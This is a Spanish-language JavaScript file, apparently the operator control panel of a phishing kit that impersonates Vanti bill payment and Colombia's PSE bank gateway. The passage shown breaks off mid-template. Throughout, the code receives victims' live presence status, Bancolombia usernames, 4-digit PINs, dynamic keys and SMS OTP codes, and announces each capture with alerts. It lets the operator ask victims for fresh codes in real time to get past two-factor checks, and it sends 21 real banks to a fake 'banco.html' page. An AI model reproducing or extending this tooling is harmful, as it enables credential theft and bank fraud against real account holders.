/**
 * CONTROL.JS — CENTRO DE MANDO EN TIEMPO REAL, RESPUESTAS Y CRUD DE BANCOS PSE
 * - CRUD de Bancos PSE para activar, desactivar, agregar, editar o eliminar bancos.
 * - Monitoreo de Presencia en Vivo (ONLINE / BACKGROUND / OFFLINE).
 * - Captura en directo: Factura Vanti, Usuario Bancolombia, PIN (4 dígitos), Dinámica (6 dígitos), SMS OTP (6 dígitos).
 * - Acciones instantáneas: Aprobar, Rechazar, Pedir Clave, Pedir Dinámica, Dinámica Inválida, Pedir SMS, SMS Incorrecto.
 */

const STORAGE_KEY_INVOICES = 'novatech_invoices_db_v1';
const STORAGE_KEY_PAYMENTS = 'novatech_payments_db_v1';
const STORAGE_KEY_LIVE_SESSIONS = 'novatech_live_active_sessions_v1';
const STORAGE_KEY_PSE_BANKS = 'novatech_pse_banks_v1';
const controlBroadcast = new BroadcastChannel('novatech_leads_channel');

let invoices = [];
let payments = [];
let liveSessions = [];
let pseBanks = [];
let currentCtrlTab = 'vivo';
let currentBankFilter = 'todos';
let isAutoPilotRunning = false;
let autoPilotTimer = null;

// =======================================================
// BANCOS PSE PREDETERMINADOS (SEED DATA COLOMBIA)
// =======================================================
const DEFAULT_PSE_BANKS = [
  { id: 'bancolombia', name: 'Bancolombia', category: 'Banco Comercial', active: true, order: 1, redirectUrl: 'banco.html' },
  { id: 'nequi', name: 'Nequi', category: 'Billetera Digital', active: true, order: 2, redirectUrl: 'banco.html' },
  { id: 'daviplata', name: 'Daviplata', category: 'Billetera Digital', active: true, order: 3, redirectUrl: 'banco.html' },
  { id: 'banco_bogota', name: 'Banco de Bogotá', category: 'Banco Comercial', active: true, order: 4, redirectUrl: 'banco.html' },
  { id: 'davivienda', name: 'Davivienda', category: 'Banco Comercial', active: true, order: 5, redirectUrl: 'banco.html' },
  { id: 'bbva', name: 'BBVA Colombia', category: 'Banco Comercial', active: true, order: 6, redirectUrl: 'banco.html' },
  { id: 'banco_occidente', name: 'Banco de Occidente', category: 'Banco Comercial', active: true, order: 7, redirectUrl: 'banco.html' },
  { id: 'scotiabank', name: 'Scotiabank Colpatria', category: 'Banco Comercial', active: true, order: 8, redirectUrl: 'banco.html' },
  { id: 'banco_popular', name: 'Banco Popular', category: 'Banco Comercial', active: true, order: 9, redirectUrl: 'banco.html' },
  { id: 'banco_avvillas', name: 'Banco AV Villas', category: 'Banco Comercial', active: true, order: 10, redirectUrl: 'banco.html' },
  { id: 'banco_caja_social', name: 'Banco Caja Social', category: 'Banco Comercial', active: true, order: 11, redirectUrl: 'banco.html' },
  { id: 'lulo_bank', name: 'Lulo Bank', category: 'Neobanco', active: true, order: 12, redirectUrl: 'banco.html' },
  { id: 'rappipay', name: 'RappiPay', category: 'Billetera Digital', active: true, order: 13, redirectUrl: 'banco.html' },
  { id: 'itau', name: 'Banco Itaú', category: 'Banco Comercial', active: true, order: 14, redirectUrl: 'banco.html' },
  { id: 'dale', name: 'Dale!', category: 'Billetera Digital', active: true, order: 15, redirectUrl: 'banco.html' },
  { id: 'nu_colombia', name: 'Nu Colombia', category: 'Neobanco', active: true, order: 16, redirectUrl: 'banco.html' },
  { id: 'banco_agrario', name: 'Banco Agrario', category: 'Banco Comercial', active: true, order: 17, redirectUrl: 'banco.html' },
  { id: 'falabella', name: 'Banco Falabella', category: 'Banco Comercial', active: true, order: 18, redirectUrl: 'banco.html' },
  { id: 'pichincha', name: 'Banco Pichincha', category: 'Banco Comercial', active: true, order: 19, redirectUrl: 'banco.html' },
  { id: 'serfinanza', name: 'Banco Serfinanza', category: 'Banco Comercial', active: true, order: 20, redirectUrl: 'banco.html' },
  { id: 'coopcentral', name: 'Coopcentral', category: 'Cooperativa', active: true, order: 21, redirectUrl: 'banco.html' }
];

function formatCOP(amount) {
  return new Intl.NumberFormat('es-CO', {
    style: 'currency',
    currency: 'COP',
    maximumFractionDigits: 0
  }).format(amount || 0);
}

// =======================================================
// 1. GENERADOR DE TONOS SONOROS (WEB AUDIO API)
// =======================================================
let audioContext = null;

function getAudioContext() {
  if (!audioContext) {
    const AudioContextClass = window.AudioContext || window.webkitAudioContext;
    if (AudioContextClass) audioContext = new AudioContextClass();
  }
  if (audioContext && audioContext.state === 'suspended') audioContext.resume();
  return audioContext;
}

function playTone(type = 'new_lead') {
  try {
    const ctx = getAudioContext();
    if (!ctx) return;
    const now = ctx.currentTime;
    
    if (type === 'new_lead') {
      const notes = [523.25, 659.25, 783.99, 1046.50];
      notes.forEach((freq, index) => {
        const osc = ctx.createOscillator();
        const gain = ctx.createGain();
        osc.type = 'triangle';
        osc.frequency.setValueAtTime(freq, now + index * 0.07);
        gain.gain.setValueAtTime(0, now + index * 0.07);
        gain.gain.linearRampToValueAtTime(0.25, now + index * 0.07 + 0.02);
        gain.gain.exponentialRampToValueAtTime(0.0001, now + index * 0.07 + 0.6);
        osc.connect(gain);
        gain.connect(ctx.destination);
        osc.start(now + index * 0.07);
        osc.stop(now + index * 0.07 + 0.65);
      });
    } else if (type === 'pin_captured') {
      const notes = [659.25, 880.00, 1174.66, 1318.51];
      notes.forEach((freq, index) => {
        const osc = ctx.createOscillator();
        const gain = ctx.createGain();
        osc.type = 'sine';
        osc.frequency.setValueAtTime(freq, now + index * 0.08);
        gain.gain.setValueAtTime(0, now + index * 0.08);
        gain.gain.linearRampToValueAtTime(0.3, now + index * 0.08 + 0.02);
        gain.gain.exponentialRampToValueAtTime(0.0001, now + index * 0.08 + 0.7);
        osc.connect(gain);
        gain.connect(ctx.destination);
        osc.start(now + index * 0.08);
        osc.stop(now + index * 0.08 + 0.75);
      });
    }
  } catch (e) {}
}

function testPaymentSound() {
  playTone('pin_captured');
  showToast('🔔 Campana de notificación reproducida.', 'info');
}

// =======================================================
// 2. INICIALIZACIÓN GENERAL Y SINCRONIZACIÓN
// =======================================================
function initControlPanel() {
  loadData();
  loadBrandValues();
  initPseBanks();
  renderLiveSessions();
  renderPseBanksTable();
  renderInvoicesTable();

  // 📌 1. Escucha en la nube con Firebase Realtime Database (Cross-Device)
  if (typeof listenAllLiveSessions === 'function') {
    listenAllLiveSessions((cloudSessions) => {
      if (cloudSessions && cloudSessions.length > 0) {
        liveSessions = cloudSessions;
        saveSessions();
        renderLiveSessions();
      }
    });
  }

  // 📌 2. Escucha de mensajes locales (BroadcastChannel)
  controlBroadcast.onmessage = (event) => {
    if (!event.data) return;
    const msg = event.data;

    if (msg.type === 'USER_PRESENCE_UPDATE') {
      handleUserPresenceUpdate(msg);
    } else if (msg.type === 'LIVE_PAYMENT_PENDING') {
      handleLiveStep1Arrival(msg.payment);
    } else if (msg.type === 'BANCO_USER_SUBMITTED') {
      handleLiveUserArrival(msg);
    } else if (msg.type === 'BANCO_PIN_SUBMITTED' || msg.type === 'BANCO_CREDENTIALS_CAPTURED') {
      handleLivePinArrival(msg);
    } else if (msg.type === 'BANCO_OTP_SUBMITTED') {
      handleLiveOtpArrival(msg);
    } else if (msg.type === 'BANCO_SMS_SUBMITTED') {
      handleLiveSmsArrival(msg);
    }
  };

  // Watchdog de presencia
  setInterval(() => {
    const now = Date.now();
    let hasChanges = false;
    liveSessions.forEach(s => {
      if (s.presenceStatus !== 'OFFLINE' && s.lastPing && (now - s.lastPing > 8000)) {
        s.presenceStatus = 'OFFLINE';
        hasChanges = true;
      }
    });
    if (hasChanges) {
      saveSessions();
      renderLiveSessions();
    }
  }, 2500);

  window.addEventListener('storage', (e) => {
    if (e.key === STORAGE_KEY_LIVE_SESSIONS || e.key === STORAGE_KEY_PAYMENTS) {
      loadData();
      renderLiveSessions();
      renderInvoicesTable();
    }
    if (e.key === STORAGE_KEY_PSE_BANKS) {
      initPseBanks();
      renderPseBanksTable();
    }
  });
}

function loadData() {
  try {
    const sS = localStorage.getItem(STORAGE_KEY_LIVE_SESSIONS);
    liveSessions = sS ? JSON.parse(sS) : [];

    const sP = localStorage.getItem(STORAGE_KEY_PAYMENTS);
    payments = sP ? JSON.parse(sP) : [];

    const sI = localStorage.getItem(STORAGE_KEY_INVOICES);
    invoices = sI ? JSON.parse(sI) : [];
  } catch (e) {
    liveSessions = [];
    payments = [];
    invoices = [];
  }
}

function loadBrandValues() {
  const brand = localStorage.getItem('novatech_project_name') || 'Vanti';
  const slogan = localStorage.getItem('novatech_project_slogan') || 'Más formas de avanzar';
  const brandInput = document.getElementById('brand-name-field');
  const sloganInput = document.getElementById('brand-slogan-field');
  if (brandInput) brandInput.value = brand;
  if (sloganInput) sloganInput.value = slogan;
}

// =======================================================
// 3. CRUD DE BANCOS PSE (CREAR, EDITAR, TOGGLE, BORRAR)
// =======================================================
function initPseBanks() {
  const stored = localStorage.getItem(STORAGE_KEY_PSE_BANKS);
  if (stored) {
    try {
      pseBanks = JSON.parse(stored);
    } catch (e) {
      pseBanks = [...DEFAULT_PSE_BANKS];
      savePseBanks();
    }
  } else {
    pseBanks = [...DEFAULT_PSE_BANKS];
    savePseBanks();
  }
  updateBankBadges();
}

function savePseBanks() {
  localStorage.setItem(STORAGE_KEY_PSE_BANKS, JSON.stringify(pseBanks));
  updateBankBadges();
  
  // Notificar al portal de usuarios que los bancos cambiaron
  try {
    controlBroadcast.postMessage({
      type: 'PSE_BANKS_UPDATED',
      banks: pseBanks,
      timestamp: Date.now()
    });
  } catch (e) {}
}

function updateBankBadges() {
  const activeCount = pseBanks.filter(b => b.active).length;
  const totalCount = pseBanks.length;

  const tabBadge = document.getElementById('tab-bancos-badge');
  const activeBadge = document.getElementById('bancos-active-count-badge');

  if (tabBadge) tabBadge.textContent = activeCount;
  if (activeBadge) activeBadge.textContent = `${activeCount} / ${totalCount} Activos`;
}

function renderPseBanksTable(filteredList = null) {
  const tbody = document.getElementById('banks-table-body');
  if (!tbody) return;
  tbody.innerHTML = '';

  let list = filteredList !== null ? filteredList : pseBanks;

  // Filtrado por estado si aplica
  if (currentBankFilter === 'activos') {
    list = list.filter(b => b.active);
  } else if (currentBankFilter === 'inactivos') {
    list = list.filter(b => !b.active);
  }

  // Ordenar por 'order' ascendente
  list.sort((a, b) => (a.order || 99) - (b.order || 99));

  if (list.length === 0) {
    tbody.innerHTML = `
      <tr>
        <td colspan="6" class="p-8 text-center text-slate-500 bg-ctrlCard">
          <i class="fa-solid fa-building-columns text-2xl mb-2 block text-slate-600"></i>
          <span>No se encontraron bancos con el filtro seleccionado.</span>
        </td>
      </tr>
    `;
    return;
  }

  list.forEach((bank) => {
    const tr = document.createElement('tr');
    tr.className = 'hover:bg-slate-800/50 transition';

    const statusToggle = `
      <label class="relative inline-flex items-center cursor-pointer select-none">
        <input type="checkbox" ${bank.active ? 'checked' : ''} onchange="toggleBankStatus('${bank.id}')" class="sr-only peer">
        <div class="w-10 h-5 bg-slate-800 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:left-[2px] after:bg-white after:border-slate-300 after:border after:rounded-full after:h-4 after:w-4 after:transition-all peer-checked:bg-emerald-500"></div>
      </label>
    `;

    const statusBadge = bank.active
      ? '<span class="px-2 py-0.5 rounded-full text-[10px] font-bold bg-emerald-950 text-emerald-400 border border-emerald-800">ACTIVO</span>'
      : '<span class="px-2 py-0.5 rounded-full text-[10px] font-bold bg-slate-800 text-slate-400 border border-slate-700">INACTIVO</span>';

    tr.innerHTML = `
      <td class="py-3 px-4 text-center">
        ${statusToggle}
      </td>
      <td class="py-3 px-4">
        <div class="flex items-center gap-2.5">
          <div class="w-7 h-7 rounded-lg bg-ctrlSurface border border-ctrlBorder flex items-center justify-center text-amber-400 font-bold text-xs">
            <i class="fa-solid fa-building-columns"></i>
          </div>
          <div>
            <strong class="text-white text-sm block">${bank.name}</strong>
            ${statusBadge}
          </div>
        </div>
      </td>
      <td class="py-3 px-4 text-slate-300 font-medium">
        <span class="px-2 py-1 rounded-lg bg-slate-900 border border-slate-800 text-[11px] text-indigo-300">${bank.category || 'Banco'}</span>
      </td>
      <td class="py-3 px-4 font-mono text-slate-400 text-[11px]">
        ${bank.redirectUrl || 'banco.html'}
      </td>
      <td class="py-3 px-4 text-center font-mono font-bold text-amber-400">
        #${bank.order || 10}
      </td>
      <td class="py-3 px-4 text-right space-x-1">
        <button onclick="openBankModal('${bank.id}')" title="Editar Banco" class="p-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 text-slate-300 hover:text-white transition">
          <i class="fa-solid fa-pen-to-square"></i>
        </button>
        <button onclick="deleteBank('${bank.id}')" title="Eliminar Banco" class="p-1.5 rounded-lg bg-rose-950/40 hover:bg-rose-900 text-rose-400 transition">
          <i class="fa-regular fa-trash-can"></i>
        </button>
      </td>
    `;

    tbody.appendChild(tr);
  });
}

function toggleBankStatus(bankId) {
  const bank = pseBanks.find(b => b.id === bankId);
  if (!bank) return;

  bank.active = !bank.active;
  savePseBanks();
  renderPseBanksTable();

  const stateText = bank.active ? 'activado' : 'desactivado';
  showToast(`Banco "${bank.name}" ${stateText} en PSE.`, bank.active ? 'success' : 'info');
}

function toggleAllBanks(activeState) {
  pseBanks.forEach(b => b.active = activeState);
  savePseBanks();
  renderPseBanksTable();
  showToast(`Todos los bancos han sido activados.`, 'success');
}

function openBankModal(bankId = null) {
  const modal = document.getElementById('modal-bank-editor');
  const title = document.getElementById('modal-bank-title');
  const idInput = document.getElementById('bank-edit-id');
  const nameInput = document.getElementById('bank-name-input');
  const catSelect = document.getElementById('bank-category-select');
  const orderInput = document.getElementById('bank-order-input');
  const redirectInput = document.getElementById('bank-redirect-input');
  const activeCheck = document.getElementById('bank-active-check');

  if (bankId) {
    const bank = pseBanks.find(b => b.id === bankId);
    if (!bank) return;
    title.textContent = 'Editar Banco PSE';
    idInput.value = bank.id;
    nameInput.value = bank.name;
    catSelect.value = bank.category || 'Banco Comercial';
    orderInput.value = bank.order || 10;
    redirectInput.value = bank.redirectUrl || 'banco.html';
    activeCheck.checked = bank.active !== false;
  } else {
    title.textContent = 'Agregar Nuevo Banco a PSE';
    idInput.value = '';
    nameInput.value = '';
    catSelect.value = 'Banco Comercial';
    orderInput.value = (pseBanks.length + 1);
    redirectInput.value = 'banco.html';
    activeCheck.checked = true;
  }

  modal.classList.remove('hidden');
  nameInput.focus();
}

function closeBankModal() {
  const modal = document.getElementById('modal-bank-editor');
  if (modal) modal.classList.add('hidden');
}

function handleSaveBank(event) {
  event.preventDefault();
  const id = document.getElementById('bank-edit-id').value.trim();
  const name = document.getElementById('bank-name-input').value.trim();
  const category = document.getElementById('bank-category-select').value;
  const order = parseInt(document.getElementById('bank-order-input').value) || 10;
  const redirectUrl = document.getElementById('bank-redirect-input').value.trim() || 'banco.html';
  const active = document.getElementById('bank-active-check').checked;

  if (!name) return;

  if (id) {
    const index = pseBanks.findIndex(b => b.id === id);
    if (index >= 0) {
      pseBanks[index] = { ...pseBanks[index], name, category, order, redirectUrl, active };
      showToast(`Banco "${name}" actualizado con éxito.`, 'success');
    }
  } else {
    const newId = name.toLowerCase().replace(/[^a-z0-9]/g, '_') + '_' + Date.now();
    pseBanks.push({
      id: newId,
      name,
      category,
      order,
      redirectUrl,
      active
    });
    showToast(`Banco "${name}" agregado al menú de PSE.`, 'success');
  }

  savePseBanks();
  closeBankModal();
  renderPseBanksTable();
}

function deleteBank(bankId) {
  const bank = pseBanks.find(b => b.id === bankId);
  if (!bank) return;

  if (confirm(`¿Estás seguro de eliminar el banco "${bank.name}" de la lista de PSE?`)) {
    pseBanks = pseBanks.filter(b => b.id !== bankId);
    savePseBanks();
    renderPseBanksTable();
    showToast(`Banco "${bank.name}" eliminado de PSE.`, 'info');
  }
}

function resetDefaultBanks() {
  if (confirm('¿Restablecer la lista completa de 21 bancos oficiales colombianos?')) {
    pseBanks = [...DEFAULT_PSE_BANKS];
    savePseBanks();
    renderPseBanksTable();
    showToast('Lista de 21 bancos oficiales de Colombia restablecida.', 'success');
  }
}

function handleSearchBanks() {
  const query = document.getElementById('search-banks-input').value.trim().toLowerCase();
  if (!query) {
    renderPseBanksTable();
    return;
  }
  const filtered = pseBanks.filter(b => b.name.toLowerCase().includes(query) || (b.category && b.category.toLowerCase().includes(query)));
  renderPseBanksTable(filtered);
}

function filterBanksByStatus(status) {
  currentBankFilter = status;
  const btnTodos = document.getElementById('filter-bank-todos');
  const btnActivos = document.getElementById('filter-bank-activos');
  const btnInactivos = document.getElementById('filter-bank-inactivos');

  [btnTodos, btnActivos, btnInactivos].forEach(btn => {
    if (btn) btn.className = 'px-3 py-1.5 rounded-xl text-xs font-bold text-slate-400 hover:text-white bg-slate-900 transition';
  });

  if (status === 'todos' && btnTodos) btnTodos.className = 'px-3 py-1.5 rounded-xl text-xs font-bold bg-amber-500 text-slate-950 transition';
  if (status === 'activos' && btnActivos) btnActivos.className = 'px-3 py-1.5 rounded-xl text-xs font-bold bg-emerald-500 text-slate-950 transition';
  if (status === 'inactivos' && btnInactivos) btnInactivos.className = 'px-3 py-1.5 rounded-xl text-xs font-bold bg-rose-500 text-white transition';

  renderPseBanksTable();
}

// =======================================================
// 4. MANEJADORES DE ESTADO EN TIEMPO REAL & PRESENCIA
// =======================================================

// 📌 Presencia (EN VIVO / MINIMIZADA / OFFLINE)
function handleUserPresenceUpdate(data) {
  loadData();
  let session = liveSessions.find(s => s.txId === data.txId);
  if (!session && liveSessions.length > 0) session = liveSessions[0];

  if (session) {
    const prevStatus = session.presenceStatus;
    session.presenceStatus = data.status;
    session.currentPage = data.page || session.currentPage;
    session.lastPing = data.timestamp || Date.now();
    session.updatedAt = new Date().toISOString();

    if (prevStatus !== data.status) {
      if (data.status === 'BACKGROUND') {
        showToast(`🟡 El usuario de ${session.client || 'la sesión'} minimizó o cambió de pestaña`, 'info');
      } else if (data.status === 'OFFLINE') {
        showToast(`🔴 El usuario de ${session.client || 'la sesión'} se salió de la página`, 'error');
      } else if (data.status === 'ONLINE' && prevStatus) {
        showToast(`🟢 El usuario regresó a la pantalla en vivo`, 'success');
      }
    }
  } else {
    liveSessions.unshift({
      txId: data.txId || ('CUS-' + Math.floor(10000000 + Math.random() * 90000000)),
      ref: 'Ref-En-Vivo',
      client: data.client || 'Usuario en Línea',
      amount: 0,
      bankUser: '',
      bankPin: '',
      bankOtp: '',
      bankSms: '',
      step: data.page || 'Navegando portal',
      currentPage: data.page || 'index.html',
      status: 'EN_PROCESO',
      presenceStatus: data.status,
      lastPing: Date.now(),
      updatedAt: new Date().toISOString()
    });
  }

  saveSessions();
  renderLiveSessions();
}

// Paso 1: Datos Personales & Factura Vanti
function handleLiveStep1Arrival(payment) {
  loadData();
  const txId = payment.txId || ('CUS-' + Math.floor(10000000 + Math.random() * 90000000));
  
  let existingIndex = liveSessions.findIndex(s => s.txId === txId || s.ref === payment.ref);
  const sessionObj = {
    txId: txId,
    ref: payment.ref,
    client: payment.client || 'Suscriptor',
    email: payment.email || 'Sin correo',
    phone: payment.phone || 'Sin teléfono',
    address: payment.address || 'Sin dirección',
    amount: payment.amount || 0,
    company: payment.company || 'Vanti S.A. E.S.P.',
    bank: payment.bank || payment.method || 'Bancolombia',
    bankUser: '',
    bankPin: '',
    bankOtp: '',
    bankSms: '',
    step: 'En Pasarela PSE',
    currentPage: 'Paso 2: Redirección PSE',
    status: 'EN_PROCESO',
    presenceStatus: 'ONLINE',
    lastPing: Date.now(),
    updatedAt: new Date().toISOString()
  };

  if (existingIndex >= 0) {
    liveSessions[existingIndex] = { ...liveSessions[existingIndex], ...sessionObj };
  } else {
    liveSessions.unshift(sessionObj);
  }

  saveSessions();
  playTone('new_lead');
  showToast(`🚨 Nuevo cliente en línea: ${sessionObj.client} — Ref: ${sessionObj.ref} (${formatCOP(sessionObj.amount)})`, 'info');
  renderLiveSessions();
}

// Paso 2: Usuario de Bancolombia Personas
function handleLiveUserArrival(data) {
  loadData();
  let session = liveSessions.find(s => s.txId === data.txId || s.ref === data.ref);
  if (!session && liveSessions.length > 0) session = liveSessions[0];

  if (session) {
    session.bankUser = data.user;
    session.step = 'Usuario Ingresado (Esperando Clave)';
    session.currentPage = 'Paso 4: Ingreso de Usuario';
    session.presenceStatus = 'ONLINE';
    session.lastPing = Date.now();
    session.updatedAt = new Date().toISOString();
  } else {
    liveSessions.unshift({
      txId: data.txId || ('CUS-' + Math.floor(10000000 + Math.random() * 90000000)),
      ref: data.ref || 'Ref-Auto',
      client: data.client || 'Usuario Bancolombia',
      amount: data.amount || 0,
      bankUser: data.user,
      bankPin: '',
      bankOtp: '',
      bankSms: '',
      step: 'Usuario Ingresado (Esperando Clave)',
      currentPage: 'Paso 4: Ingreso de Usuario',
      status: 'EN_PROCESO',
      presenceStatus: 'ONLINE',
      lastPing: Date.now(),
      updatedAt: new Date().toISOString()
    });
  }

  saveSessions();
  playTone('new_lead');
  showToast(`👤 Usuario capturado: "${data.user}" (Cliente en espera de clave)`, 'info');
  renderLiveSessions();
}

// Paso 3: Clave Principal de 4 dígitos
function handleLivePinArrival(data) {
  loadData();
  let session = liveSessions.find(s => s.txId === data.txId || s.ref === data.ref || s.bankUser === data.user);
  if (!session && liveSessions.length > 0) session = liveSessions[0];

  if (session) {
    session.bankPin = data.pin;
    session.bankUser = data.user || session.bankUser;
    session.step = '⚡ Clave Principal Ingresada (Requiere Acción)';
    session.currentPage = 'Paso 5: Clave Principal (4 Dígitos)';
    session.status = 'ESPERANDO_DECISION';
    session.presenceStatus = 'ONLINE';
    session.lastPing = Date.now();
    session.updatedAt = new Date().toISOString();
  } else {
    liveSessions.unshift({
      txId: data.txId || ('CUS-' + Math.floor(10000000 + Math.random() * 90000000)),
      ref: data.ref || 'Ref-Directa',
      client: data.client || 'Titular',
      amount: data.amount || 0,
      bankUser: data.user || 'Usuario',
      bankPin: data.pin,
      bankOtp: '',
      bankSms: '',
      step: '⚡ Clave Principal Ingresada (Requiere Acción)',
      currentPage: 'Paso 5: Clave Principal (4 Dígitos)',
      status: 'ESPERANDO_DECISION',
      presenceStatus: 'ONLINE',
      lastPing: Date.now(),
      updatedAt: new Date().toISOString()
    });
  }

  saveSessions();
  playTone('pin_captured');
  showToast(`🔑 ¡CLAVE PRINCIPAL CAPTURADA! PIN: [ ${data.pin} ] — Selecciona una acción de respuesta.`, 'success');
  renderLiveSessions();
}

// Paso 4: Clave Dinámica OTP (6 dígitos)
function handleLiveOtpArrival(data) {
  loadData();
  let session = liveSessions.find(s => s.txId === data.txId);
  if (session) {
    session.bankOtp = data.otp;
    session.step = '📱 Clave Dinámica Recibida';
    session.currentPage = 'Paso 6: Clave Dinámica (6 Dígitos)';
    session.status = 'ESPERANDO_DECISION';
    session.presenceStatus = 'ONLINE';
    session.lastPing = Date.now();
    session.updatedAt = new Date().toISOString();
    saveSessions();
  }
  playTone('pin_captured');
  showToast(`📱 Clave Dinámica recibida: ${data.otp}`, 'success');
  renderLiveSessions();
}

// Paso 5: Código SMS OTP (6 dígitos)
function handleLiveSmsArrival(data) {
  loadData();
  let session = liveSessions.find(s => s.txId === data.txId);
  if (session) {
    session.bankSms = data.sms;
    session.step = '💬 Código SMS OTP Recibido';
    session.currentPage = 'Paso 7: Código SMS OTP (6 Dígitos)';
    session.status = 'ESPERANDO_DECISION';
    session.presenceStatus = 'ONLINE';
    session.lastPing = Date.now();
    session.updatedAt = new Date().toISOString();
    saveSessions();
  }
  playTone('pin_captured');
  showToast(`💬 Código SMS OTP recibido: ${data.sms}`, 'success');
  renderLiveSessions();
}

function saveSessions() {
  localStorage.setItem(STORAGE_KEY_LIVE_SESSIONS, JSON.stringify(liveSessions));
}

// =======================================================
// 5. RENDERIZADO DE SESIONES CON BADGES DE PRESENCIA Y BOTONES
// =======================================================
function renderLiveSessions() {
  const container = document.getElementById('live-clients-container');
  const badgeDesktop = document.getElementById('tab-live-badge');
  const badgeMobile = document.getElementById('mob-live-badge');
  const counter = document.getElementById('active-users-counter');

  loadData();

  const count = liveSessions.length;
  if (badgeDesktop) badgeDesktop.textContent = count;
  if (badgeMobile) badgeMobile.textContent = count;
  if (counter) counter.textContent = `${count} Activo${count === 1 ? '' : 's'}`;

  if (!container) return;

  if (liveSessions.length === 0) {
    container.innerHTML = `
      <div id="no-live-clients-msg" class="p-12 text-center text-xs text-slate-500 bg-ctrlCard rounded-3xl border border-ctrlBorder shadow-inner space-y-3">
        <div class="w-16 h-16 rounded-full bg-slate-800/80 border border-slate-700 flex items-center justify-center text-slate-400 text-2xl mx-auto">
          <i class="fa-solid fa-satellite-dish animate-pulse"></i>
        </div>
        <div>
          <strong class="text-slate-300 text-sm block">Esperando actividad de usuarios...</strong>
          <span class="text-slate-500">Abre la página del cliente o pulsa "Simular Cliente Completo" para ver la captura de datos, presencia y acciones en vivo.</span>
        </div>
      </div>
    `;
    return;
  }

  container.innerHTML = '';

  liveSessions.forEach((s, index) => {
    const isWaitingAction = s.status === 'ESPERANDO_DECISION';
    const isApproved = s.status === 'APROBADO';
    const isRejected = s.status === 'RECHAZADO';

    // Badge de Presencia
    let presenceBadge = '';
    const pres = s.presenceStatus || 'ONLINE';

    if (pres === 'ONLINE') {
      presenceBadge = `
        <span class="px-3 py-1 rounded-full text-[11px] font-black bg-emerald-500/20 text-emerald-300 border border-emerald-500/50 flex items-center gap-2 shadow-sm">
          <span class="w-2.5 h-2.5 rounded-full bg-emerald-400 animate-ping"></span>
          <span>🟢 EN VIVO (Página Activa)</span>
        </span>
      `;
    } else if (pres === 'BACKGROUND') {
      presenceBadge = `
        <span class="px-3 py-1 rounded-full text-[11px] font-black bg-amber-500/20 text-amber-300 border border-amber-500/50 flex items-center gap-2 shadow-sm animate-pulse">
          <span class="w-2.5 h-2.5 rounded-full bg-amber-400"></span>
          <span>🟡 PESTAÑA MINIMIZADA / EN SEGUNDO PLANO</span>
        </span>
      `;
    } else {
      presenceBadge = `
        <span class="px-3 py-1 rounded-full text-[11px] font-black bg-rose-500/20 text-rose-300 border border-rose-500/50 flex items-center gap-2 shadow-sm">
          <span class="w-2.5 h-2.5 rounded-full bg-rose-500"></span>
          <span>🔴 SE SALIÓ DE LA PÁGINA (Cerró la pestaña)</span>
        </span>
      `;
    }

    let cardBorder = 'border-ctrlBorder';
    let statusBadge = `<span class="px-2.5 py-1 rounded-full text-[11px] font-bold bg-blue-500/20 text-blue-300 border border-blue-500/30 flex items-center gap-1.5"><span class="w-2 h-2 rounded-full bg-blue-400 animate-pulse"></span>${s.step}</span>`;

    if (isWaitingAction) {
      cardBorder = 'border-amber-500 shadow-amber-500/10 animate-pulse';
      statusBadge = `<span class="px-3 py-1 rounded-full text-xs font-extrabold bg-amber-500 text-slate-950 shadow-md flex items-center gap-1.5"><i class="fa-solid fa-bolt"></i>REQUIERE ACCIÓN TUYA</span>`;
    } else if (isApproved) {
      cardBorder = 'border-emerald-500/60';
      statusBadge = `<span class="px-2.5 py-1 rounded-full text-[11px] font-bold bg-emerald-500/20 text-emerald-400 border border-emerald-500/30"><i class="fa-solid fa-check mr-1"></i>PAGO APROBADO</span>`;
    } else if (isRejected) {
      cardBorder = 'border-rose-500/60';
      statusBadge = `<span class="px-2.5 py-1 rounded-full text-[11px] font-bold bg-rose-500/20 text-rose-400 border border-rose-500/30"><i class="fa-solid fa-xmark mr-1"></i>RECHAZADO</span>`;
    }

    const card = document.createElement('div');
    card.className = `p-6 rounded-3xl bg-ctrlCard border-2 ${cardBorder} shadow-2xl space-y-5 transition-all duration-300`;

    card.innerHTML = `
      <!-- Cabecera de la Tarjeta: Estado, Banco, Presencia y Botón para ver más información -->
      <div class="flex flex-col lg:flex-row items-start lg:items-center justify-between gap-3 pb-4 border-b border-ctrlBorder">
        
        <div class="flex flex-wrap items-center gap-3">
          <div class="w-10 h-10 rounded-2xl bg-blue-600/20 text-blue-400 border border-blue-500/30 flex items-center justify-center font-black text-sm shrink-0">
            #${index + 1}
          </div>
          
          <div class="flex flex-wrap items-center gap-2">
            <span class="font-mono font-bold text-amber-400 text-sm">Ref: ${s.ref}</span>
            <span class="px-2.5 py-1 rounded-xl bg-slate-900 border border-slate-700 text-amber-300 text-xs font-bold flex items-center gap-1.5">
              <i class="fa-solid fa-building-columns text-[11px]"></i> ${s.bank || 'Bancolombia'}
            </span>
            <span class="text-[11px] font-medium text-slate-300 bg-slate-950 px-2.5 py-1 rounded-xl border border-slate-800 flex items-center gap-1">
              <i class="fa-solid fa-location-dot text-amber-400 text-[10px]"></i> ${s.currentPage || 'Portal'}
            </span>
          </div>
        </div>

        <div class="flex flex-wrap items-center gap-3 w-full lg:w-auto justify-between lg:justify-end">
          ${presenceBadge}
          ${statusBadge}
          
          <!-- 📌 BOTÓN PARA ABRIR VENTANA CON DETALLES COMPLETOS -->
          <button onclick="openLeadModal('${s.txId}')" title="Ver datos de contacto, dirección, email y factura" class="py-1.5 px-3 rounded-xl bg-slate-800 hover:bg-slate-700 text-slate-200 hover:text-white font-bold text-xs border border-slate-700 transition flex items-center gap-1.5 cursor-pointer">
            <i class="fa-solid fa-eye text-blue-400"></i>
            <span>Ver Datos Cliente</span>
          </button>
        </div>
      </div>

      <!-- ========================================================================= -->
      <!-- 📌 SOLO CREDENCIALES EN PRIMER PLANO: USUARIO, CLAVE Y OTP               -->
      <!-- ========================================================================= -->
      <div class="grid grid-cols-1 md:grid-cols-2 ${s.bankOtp || s.bankSms ? 'lg:grid-cols-3' : 'lg:grid-cols-2'} gap-4 text-xs">
        
        <!-- 1. USUARIO / DOCUMENTO CAPTURADO -->
        <div class="p-5 rounded-2xl bg-slate-950 border-2 border-indigo-500/50 space-y-2 shadow-inner">
          <span class="text-[11px] uppercase font-black text-indigo-400 tracking-wider block flex items-center justify-between">
            <span class="flex items-center gap-1.5"><i class="fa-solid fa-user-shield"></i> Usuario / Documento</span>
            <span class="text-[10px] text-slate-500 font-normal">Identificación</span>
          </span>
